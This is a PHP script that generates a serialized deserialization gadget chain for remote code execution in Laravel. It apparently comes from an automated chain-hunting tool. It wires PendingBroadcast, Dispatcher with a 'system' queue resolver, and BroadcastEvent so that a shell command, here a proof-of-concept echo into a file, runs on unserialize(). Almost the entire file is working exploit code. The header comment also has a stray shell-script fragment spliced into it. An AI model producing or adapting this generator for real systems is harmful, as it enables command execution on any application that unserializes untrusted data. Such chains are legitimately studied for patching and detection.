<?php
/**
 * PHP deserialization-chain payload generator
 * project: laravel  chain: rce-1
 * chain: Strict gadget-chain test for rce-1 (RCE). Uses only strict_unserialize.php; after unserialize() no application method is called - only PHP magic methods. set -u cd "$(dirname "$0")/../.." export PATH=/data/phpggc-hunt/bi
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-1.php > payload.ser
 */

namespace Illuminate\Broadcasting {
#[\AllowDynamicProperties]
class PendingBroadcast {
    public $events;
    public $event;
}

#[\AllowDynamicProperties]
class BroadcastEvent {
    public $event;
    public $tries;
    public $timeout;
    public $backoff;
    public $maxExceptions;
    public $deleteWhenMissingModels;
    public $connection;
    public $queue;
    public $messageGroup;
    public $deduplicator;
    public $debounceOwner;
    public $uniqueLockOwner;
    public $delay;
    public $afterCommit;
    public $middleware;
    public $chained;
    public $chainConnection;
    public $chainQueue;
    public $chainCatchCallbacks;
}
}

namespace Illuminate\Bus {
#[\AllowDynamicProperties]
class Dispatcher {
    public $container;
    public $pipeline;
    public $pipes;
    public $handlers;
    public $queueResolver;
    public $allowsDispatchingAfterResponses;
}
}

namespace Illuminate\Container {
#[\AllowDynamicProperties]
class Container {
    public $resolved;
    public $bindings;
    public $methodBindings;
    public $instances;
    public $scopedInstances;
    public $aliases;
    public $abstractAliases;
    public $extenders;
    public $tags;
    public $buildStack;
    public $with;
    public $contextual;
    public $contextualAttributes;
    public $checkedForAttributeBindings;
    public $checkedForSingletonOrScopedAttributes;
    public $reboundCallbacks;
    public $globalBeforeResolvingCallbacks;
    public $globalResolvingCallbacks;
    public $globalAfterResolvingCallbacks;
    public $beforeResolvingCallbacks;
    public $resolvingCallbacks;
    public $afterResolvingCallbacks;
    public $afterResolvingAttributeCallbacks;
    public $environmentResolver;
}
}

namespace Illuminate\Pipeline {
#[\AllowDynamicProperties]
class Pipeline {
    public $container;
    public $passable;
    public $pipes;
    public $method;
    public $finally;
    public $withinTransaction;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Illuminate\\Broadcasting\\PendingBroadcast'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00events", "\x00*\x00event"];
$v2 = (new \ReflectionClass('Illuminate\\Bus\\Dispatcher'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00container", "\x00*\x00pipeline", "\x00*\x00pipes", "\x00*\x00handlers", "\x00*\x00queueResolver", "\x00*\x00allowsDispatchingAfterResponses"];
$v3 = (new \ReflectionClass('Illuminate\\Container\\Container'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00*\x00resolved", "\x00*\x00bindings", "\x00*\x00methodBindings", "\x00*\x00instances", "\x00*\x00scopedInstances", "\x00*\x00aliases", "\x00*\x00abstractAliases", "\x00*\x00extenders", "\x00*\x00tags", "\x00*\x00buildStack", "\x00*\x00with", "contextual", "contextualAttributes", "\x00*\x00checkedForAttributeBindings", "\x00*\x00checkedForSingletonOrScopedAttributes", "\x00*\x00reboundCallbacks", "\x00*\x00globalBeforeResolvingCallbacks", "\x00*\x00globalResolvingCallbacks", "\x00*\x00globalAfterResolvingCallbacks", "\x00*\x00beforeResolvingCallbacks", "\x00*\x00resolvingCallbacks", "\x00*\x00afterResolvingCallbacks", "\x00*\x00afterResolvingAttributeCallbacks", "\x00*\x00environmentResolver"];
setp($v3, "resolved", []);
setp($v3, "bindings", []);
setp($v3, "methodBindings", []);
setp($v3, "instances", []);
setp($v3, "scopedInstances", []);
setp($v3, "aliases", []);
setp($v3, "abstractAliases", []);
setp($v3, "extenders", []);
setp($v3, "tags", []);
setp($v3, "buildStack", []);
setp($v3, "with", []);
setp($v3, "contextual", []);
setp($v3, "contextualAttributes", []);
setp($v3, "checkedForAttributeBindings", []);
setp($v3, "checkedForSingletonOrScopedAttributes", []);
setp($v3, "reboundCallbacks", []);
setp($v3, "globalBeforeResolvingCallbacks", []);
setp($v3, "globalResolvingCallbacks", []);
setp($v3, "globalAfterResolvingCallbacks", []);
setp($v3, "beforeResolvingCallbacks", []);
setp($v3, "resolvingCallbacks", []);
setp($v3, "afterResolvingCallbacks", []);
setp($v3, "afterResolvingAttributeCallbacks", []);
setp($v3, "environmentResolver", null);
setp($v2, "container", $v3);
$v28 = (new \ReflectionClass('Illuminate\\Pipeline\\Pipeline'))->newInstanceWithoutConstructor();
$v28->__props = ["\x00*\x00container", "\x00*\x00passable", "\x00*\x00pipes", "\x00*\x00method", "\x00*\x00finally", "\x00*\x00withinTransaction"];
setp($v28, "container", $v3);
setp($v28, "passable", null);
setp($v28, "pipes", []);
setp($v28, "method", "handle");
setp($v28, "finally", null);
setp($v28, "withinTransaction", false);
setp($v2, "pipeline", $v28);
setp($v2, "pipes", []);
setp($v2, "handlers", []);
setp($v2, "queueResolver", "system");
setp($v2, "allowsDispatchingAfterResponses", true);
setp($v1, "events", $v2);
$v39 = (new \ReflectionClass('Illuminate\\Broadcasting\\BroadcastEvent'))->newInstanceWithoutConstructor();
$v39->__props = ["event", "tries", "timeout", "backoff", "maxExceptions", "deleteWhenMissingModels", "connection", "queue", "messageGroup", "deduplicator", "debounceOwner", "uniqueLockOwner", "delay", "afterCommit", "middleware", "chained", "chainConnection", "chainQueue", "chainCatchCallbacks"];
$v40 = new \stdClass();
$v40->__props = [];
setp($v39, "event", $v40);
setp($v39, "tries", null);
setp($v39, "timeout", null);
setp($v39, "backoff", null);
setp($v39, "maxExceptions", null);
setp($v39, "deleteWhenMissingModels", true);
setp($v39, "connection", "echo HUNT_RCE_laravel_13_42_0_rce1 > /data/phpggc-hunt/projects/laravel/exh/gen/../work/rce-1-proof.txt");
setp($v39, "queue", null);
setp($v39, "messageGroup", null);
setp($v39, "deduplicator", null);
setp($v39, "debounceOwner", "");
setp($v39, "uniqueLockOwner", "");
setp($v39, "delay", null);
setp($v39, "afterCommit", null);
setp($v39, "middleware", []);
setp($v39, "chained", []);
setp($v39, "chainConnection", null);
setp($v39, "chainQueue", null);
setp($v39, "chainCatchCallbacks", null);
setp($v1, "event", $v39);

echo hunt_ws($v1);
}
